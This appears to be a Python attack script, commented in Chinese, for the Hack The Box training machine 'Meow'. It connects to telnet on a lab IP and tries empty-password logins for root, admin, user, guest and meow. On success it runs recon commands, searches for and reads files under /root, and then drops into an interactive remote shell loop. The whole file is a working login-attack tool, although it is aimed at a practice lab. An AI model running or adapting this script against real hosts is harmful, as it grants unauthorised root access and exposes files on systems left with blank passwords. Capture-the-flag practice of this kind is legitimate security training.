#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Meow HTB - 空密码攻击
根据描述：使用空密码登录root
"""

import socket
import time

def try_empty_password(host, port, username):
    """尝试空密码登录"""
    print(f"[*] 尝试: {username}:(空密码)")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((host, port))
        
        # 读取欢迎信息
        time.sleep(0.5)
        welcome = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"\n服务器欢迎信息:")
        print("=" * 60)
        print(welcome)
        print("=" * 60)
        print()
        
        # 发送用户名
        s.send((username + "\n").encode())
        time.sleep(0.5)
        
        # 读取密码提示
        prompt = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"密码提示:")
        print(prompt)
        print()
        
        # 发送空密码（直接回车）
        s.send(b"\n")
        time.sleep(2)
        
        # 读取响应
        response = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"登录响应:")
        print("=" * 60)
        print(response)
        print("=" * 60)
        print()
        
        # 检查是否成功
        if "incorrect" in response.lower() or "failed" in response.lower():
            print(f"[-] 失败")
            s.close()
            return False, None
        
        # 尝试执行命令验证
        print("[*] 尝试执行命令验证...")
        s.send(b"whoami\n")
        time.sleep(1)
        verify = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"whoami输出:")
        print(verify)
        print()
        
        if verify and len(verify) > 0:
            print(f"[+] 成功! 用户: {username}, 密码: (空)")
            return True, s
        
        s.close()
        return False, None
        
    except Exception as e:
        print(f"[-] 错误: {e}")
        return False, None

def main():
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("HTB Meow - 空密码攻击")
    print("=" * 60)
    print()
    print(f"目标: {host}:{port}")
    print("提示: 机器描述说使用空密码")
    print()
    
    # 尝试常见用户名 + 空密码
    usernames = ["root", "admin", "user", "guest", "meow"]
    
    for username in usernames:
        print(f"\n{'='*60}")
        print(f"测试用户: {username}")
        print('='*60)
        
        success, sock = try_empty_password(host, port, username)
        
        if success:
            print()
            print("=" * 60)
            print("[+] 登录成功!")
            print("=" * 60)
            print()
            
            # 执行命令
            commands = [
                "id",
                "pwd",
                "ls -la",
                "cat /etc/os-release",
                "find / -name 'flag.txt' 2>/dev/null",
                "find / -name '*.txt' -path '/root/*' 2>/dev/null",
                "cat /root/flag.txt 2>/dev/null",
                "ls -la /root/",
                "cat /root/*.txt 2>/dev/null"
            ]
            
            print("[*] 执行命令收集信息...")
            print()
            
            for cmd in commands:
                print(f"$ {cmd}")
                sock.send((cmd + "\n").encode())
                time.sleep(1)
                
                try:
                    output = sock.recv(8192).decode('utf-8', errors='ignore')
                    print(output)
                except:
                    print("(无输出)")
                
                print()
            
            # 交互模式
            print("=" * 60)
            print("[*] 进入交互模式")
            print("[*] 输入命令，Ctrl+C退出")
            print("=" * 60)
            print()
            
            try:
                while True:
                    cmd = input("# ")
                    if cmd.strip():
                        sock.send((cmd + "\n").encode())
                        time.sleep(0.5)
                        
                        try:
                            output = sock.recv(8192).decode('utf-8', errors='ignore')
                            print(output)
                        except:
                            pass
            except KeyboardInterrupt:
                print("\n[*] 退出")
            
            sock.close()
            return
        
        time.sleep(1)  # 避免太快
    
    print()
    print("=" * 60)
    print("[-] 所有用户名都失败了")
    print("=" * 60)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
    except Exception as e:
        print(f"\n[-] 错误: {e}")
        import traceback
        traceback.print_exc()
